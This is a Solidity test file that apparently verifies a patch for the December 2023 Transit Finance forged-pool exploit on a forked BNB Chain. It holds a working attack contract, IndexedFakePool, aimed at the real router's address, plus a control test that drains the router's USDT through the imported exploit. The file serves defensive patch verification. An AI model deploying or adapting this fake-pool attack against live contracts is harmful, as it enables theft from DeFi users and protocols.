// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import {ContractTest, ExactInputV3SwapParams} from "./TransitFinance_exp.sol";

// Patch verification for the Transit Finance (Dec 2023) forged-pool exploit.
//
// The fix (patch/fix.diff) is Transit Finance's own commit 97742b9 "Fixed v3 verify pool"
// (transit-core-v5): _verifyPool() ends with
//     _verifyCallback(pool, poolSalt, address(uint160(pool)));
// so every hop's pool address must be the CREATE2 address of an allowed V3 factory before
// the router calls its swap(). The patched runtime in patch/runtime/<address>.hex is the
// patched source compiled with the on-chain contract's exact compiler settings; it is built
// by crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode.
//
// The attack is the PoC's own ContractTest (it is both the attacker and the fake pool), the
// same contract the Playground deploys as the exploit.
//
// Run: _shared/run_poc.sh 2023-12-TransitFinance_exp --match-path test/TransitFinance_patch.sol -vv

interface ITransitRouterV5 {
    function transitFee() external view returns (uint256, uint256);
    function exactInputV3Swap(ExactInputV3SwapParams calldata params) external payable returns (uint256 returnAmount);
}

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

contract TransitFinancePatchTest is Test {
    ITransitRouterV5 constant ROUTER = ITransitRouterV5(0x00000047bB99ea4D791bb749D970DE71EE0b1A34);
    address constant POOL_USD_WBNB = 0x36696169C63e42cd08ce11f5deeBbCeBae652050; // real PancakeSwap V3 pool, token0 = USDT, token1 = WBNB
    IERC20Min constant USDT = IERC20Min(0x55d398326f99059fF775485246999027B3197955);
    address constant WBNB = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
    uint256 constant ONE_FOR_ZERO = 1 << 255; // direction bit used by the router
    uint256 constant PANCAKE_V3_INDEX = 1 << 248; // factory index 1, as in the PoC's pools[1]

    string constant PATCHED_RUNTIME = "patch/runtime/0x00000047bb99ea4d791bb749d970de71ee0b1a34.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 34_506_417 - 1);
        vm.label(address(ROUTER), "TransitSwapRouterV5");
        vm.label(POOL_USD_WBNB, "PancakeV3 USDT/WBNB");
    }

    function _applyPatch() internal {
        vm.etch(address(ROUTER), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _attacker() internal returns (ContractTest attacker) {
        attacker = new ContractTest();
        vm.deal(address(attacker), 1); // the PoC's deal(address(this), 1)
    }

    /// Control: on the original router the forged hop drains the router's USDT into BNB.
    function test_vulnerable_forgedPoolDrainsRouter() public {
        ContractTest attacker = _attacker();
        uint256 routerUsdtBefore = USDT.balanceOf(address(ROUTER));
        attacker.testExploit();
        emit log_named_decimal_uint("vulnerable: router USDT before", routerUsdtBefore, 18);
        emit log_named_decimal_uint("vulnerable: router USDT after", USDT.balanceOf(address(ROUTER)), 18);
        emit log_named_decimal_uint("vulnerable: attacker BNB", address(attacker).balance, 18);
        assertGt(routerUsdtBefore, 40_000 ether);
        assertEq(USDT.balanceOf(address(ROUTER)), 0, "router USDT drained");
        assertGt(address(attacker).balance, 170 ether, "attacker gains ~173.9 BNB");
    }

    /// The patched router: the same attack reverts on the fake pool; nothing leaves the router.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        ContractTest attacker = _attacker();
        uint256 routerUsdtBefore = USDT.balanceOf(address(ROUTER));
        uint256 poolWbnbBefore = IERC20Min(WBNB).balanceOf(POOL_USD_WBNB);

        vm.expectRevert(bytes("Callback bad pool indexed"));
        attacker.testExploit();

        emit log_named_decimal_uint("patched: router USDT after", USDT.balanceOf(address(ROUTER)), 18);
        emit log_named_decimal_uint("patched: attacker BNB", address(attacker).balance, 18);
        assertEq(USDT.balanceOf(address(ROUTER)), routerUsdtBefore, "router keeps its USDT");
        assertEq(IERC20Min(WBNB).balanceOf(POOL_USD_WBNB), poolWbnbBefore, "real pool untouched");
        assertEq(address(attacker).balance, 1, "attacker keeps only its 1 wei");
    }

    /// Variant: the same fake pool tagged with the real Pancake V3 factory index (1) is also
    /// rejected, by the CREATE2 address comparison itself.
    function test_patched_fakePoolWithRealFactoryIndexRejected() public {
        _applyPatch();
        IndexedFakePool attacker = new IndexedFakePool();
        vm.deal(address(attacker), 1);
        uint256 routerUsdtBefore = USDT.balanceOf(address(ROUTER));

        vm.expectRevert(bytes("Callback bad pool"));
        attacker.attack();

        assertEq(USDT.balanceOf(address(ROUTER)), routerUsdtBefore, "router keeps its USDT");
        assertEq(address(attacker).balance, 1, "attacker keeps only its 1 wei");
    }

    function _params(address src, address dst, address receiver, uint256 amount, uint256 pool)
        internal
        view
        returns (ExactInputV3SwapParams memory p)
    {
        (uint256 aggregateFee,) = ROUTER.transitFee();
        uint256[] memory pools = new uint256[](1);
        pools[0] = pool;
        p = ExactInputV3SwapParams({
            srcToken: src,
            dstToken: dst,
            dstReceiver: receiver,
            wrappedToken: WBNB,
            amount: amount,
            minReturnAmount: 1,
            fee: (amount * aggregateFee) / 10000, // the standard fee, so no fee signature is needed
            deadline: block.timestamp,
            pools: pools,
            signature: bytes(""),
            channel: ""
        });
    }

    /// Honest swap BNB -> USDT through the real Pancake V3 pool still works on the patched router.
    function test_patched_honestSwapBnbToUsdt() public {
        _applyPatch();
        address alice = makeAddr("alice");
        vm.deal(alice, 1 ether);
        uint256 routerUsdtBefore = USDT.balanceOf(address(ROUTER));

        ExactInputV3SwapParams memory p =
            _params(address(0), address(USDT), alice, 1 ether, ONE_FOR_ZERO | PANCAKE_V3_INDEX | uint160(POOL_USD_WBNB));
        vm.prank(alice);
        uint256 out = ROUTER.exactInputV3Swap{value: 1 ether}(p);

        emit log_named_decimal_uint("patched: alice USDT for 1 BNB", out, 18);
        assertEq(USDT.balanceOf(alice), out, "alice receives the swap output");
        assertGt(out, 200 ether, "1 BNB buys a market amount of USDT");
        assertEq(USDT.balanceOf(address(ROUTER)), routerUsdtBefore, "router balance untouched");
    }

    /// Honest swap USDT -> BNB (the attack's real hop, done honestly) still works on the patched router.
    function test_patched_honestSwapUsdtToBnb() public {
        _applyPatch();
        address bob = makeAddr("bob");
        deal(address(USDT), bob, 1_000 ether);
        uint256 routerUsdtBefore = USDT.balanceOf(address(ROUTER));

        ExactInputV3SwapParams memory p =
            _params(address(USDT), address(0), bob, 1_000 ether, PANCAKE_V3_INDEX | uint160(POOL_USD_WBNB));
        vm.startPrank(bob);
        USDT.approve(address(ROUTER), 1_000 ether);
        uint256 out = ROUTER.exactInputV3Swap(p);
        vm.stopPrank();

        emit log_named_decimal_uint("patched: bob BNB for 1,000 USDT", out, 18);
        assertEq(bob.balance, out, "bob receives native BNB");
        assertGt(out, 3 ether, "1,000 USDT buys a market amount of BNB");
        assertEq(USDT.balanceOf(bob), 0, "bob's USDT was spent");
        assertGe(USDT.balanceOf(address(ROUTER)), routerUsdtBefore, "router's stranded USDT not spent");
    }
}

/// The PoC's fake pool, with pools[0] carrying factory index 1 (the allowed Pancake V3 factory)
/// instead of 0. Everything else is ContractTest's attack.
contract IndexedFakePool {
    address constant ROUTER = 0x00000047bB99ea4D791bb749D970DE71EE0b1A34;
    address constant USD = 0x55d398326f99059fF775485246999027B3197955;
    address constant WBNB = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;

    function attack() external {
        uint256[] memory pools = new uint256[](2);
        pools[0] = (1 << 248) | uint256(uint160(address(this)));
        pools[1] = (1 << 248) | uint256(uint160(0x36696169C63e42cd08ce11f5deeBbCeBae652050));
        ExactInputV3SwapParams memory params = ExactInputV3SwapParams({
            srcToken: address(0),
            dstToken: address(0),
            dstReceiver: address(this),
            wrappedToken: WBNB,
            amount: 1,
            minReturnAmount: 0,
            fee: 0,
            deadline: block.timestamp,
            pools: pools,
            signature: bytes(""),
            channel: ""
        });
        ITransitRouterV5(ROUTER).exactInputV3Swap{value: 1}(params);
    }

    function token0() external pure returns (address) {
        return WBNB;
    }

    function token1() external pure returns (address) {
        return USD;
    }

    function fee() external pure returns (uint24) {
        return 0;
    }

    function swap(address, bool, int256, uint160, bytes calldata) external view returns (int256, int256) {
        int256 bal = int256(IERC20Min(USD).balanceOf(ROUTER));
        return (-bal, -bal);
    }

    receive() external payable {}
}
